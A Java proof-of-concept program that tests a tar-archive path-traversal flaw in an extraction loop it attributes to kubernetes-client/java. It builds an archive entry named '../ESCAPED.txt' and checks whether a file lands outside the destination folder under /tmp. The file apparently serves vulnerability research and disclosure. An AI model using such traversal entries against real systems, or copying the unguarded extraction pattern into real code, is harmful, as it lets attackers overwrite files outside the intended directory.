import org.apache.commons.io.FilenameUtils;
import org.apache.commons.compress.archivers.ArchiveEntry;
import org.apache.commons.compress.archivers.ArchiveInputStream;
import org.apache.commons.compress.archivers.tar.*;
import org.apache.commons.compress.compressors.gzip.GzipCompressorInputStream;
import org.apache.commons.io.IOUtils;
import java.io.*;
import java.nio.file.*;

public class Poc {
  // EXACT COPY of the loop body from Copy.copyDirectoryFromPodAsync (kubernetes-client/java)
  static void extract(InputStream is, Path destination) throws IOException {
    try (ArchiveInputStream archive = new TarArchiveInputStream(new GzipCompressorInputStream(is))) {
      for (ArchiveEntry entry = archive.getNextEntry(); entry != null; entry = archive.getNextEntry()) {
        if (!archive.canReadEntryData(entry)) { System.out.println("  skip: " + entry); continue; }
        String normalName = FilenameUtils.normalize(entry.getName());
        if (normalName == null) { throw new IOException("Invalid entry: " + entry.getName()); }
        File f = new File(destination.toFile(), normalName);
        if (entry.isDirectory()) {
          if (!f.isDirectory() && !f.mkdirs()) throw new IOException("create directory failed: " + f);
        } else {
          File parent = f.getParentFile();
          if (!parent.isDirectory() && !parent.mkdirs()) throw new IOException("create directory failed: " + parent);
          try (OutputStream fs = new FileOutputStream(f)) { IOUtils.copy(archive, fs); fs.flush(); }
        }
        System.out.println("  wrote: " + f.getCanonicalPath());
      }
    }
  }

  static byte[] tarGz(String entryName, String content) throws IOException {
    ByteArrayOutputStream bos = new ByteArrayOutputStream();
    try (TarArchiveOutputStream tos = new TarArchiveOutputStream(new java.util.zip.GZIPOutputStream(bos))) {
      tos.setLongFileMode(TarArchiveOutputStream.LONGFILE_POSIX);
      byte[] data = content.getBytes();
      TarArchiveEntry e = new TarArchiveEntry(entryName);
      e.setSize(data.length);
      tos.putArchiveEntry(e);
      tos.write(data);
      tos.closeArchiveEntry();
    }
    return bos.toByteArray();
  }

  public static void main(String[] a) throws Exception {
    System.out.println("=== 1. what FilenameUtils.normalize does with traversal ===");
    for (String s : new String[]{"good.txt", "../../escape.txt", "a/../../b.txt", ".."}) {
      System.out.printf("  %-16s -> %s%n", s, FilenameUtils.normalize(s));
    }

    Path base = Paths.get("/tmp/poc/dest");
    Files.createDirectories(base);

    System.out.println("\n=== 2. CONTROL: benign entry ===");
    extract(new ByteArrayInputStream(tarGz("good.txt", "benign")), base);

    System.out.println("\n=== 3. TREATMENT: traversal entry from the pod ===");
    Path outside = Paths.get("/tmp/poc/ESCAPED.txt");
    Files.deleteIfExists(outside);
    System.out.println("  target outside dest: " + outside);
    extract(new ByteArrayInputStream(tarGz("../ESCAPED.txt", "pwned")), base);
    System.out.println("  ESCAPED.txt exists outside destination? " + Files.exists(outside));
  }
}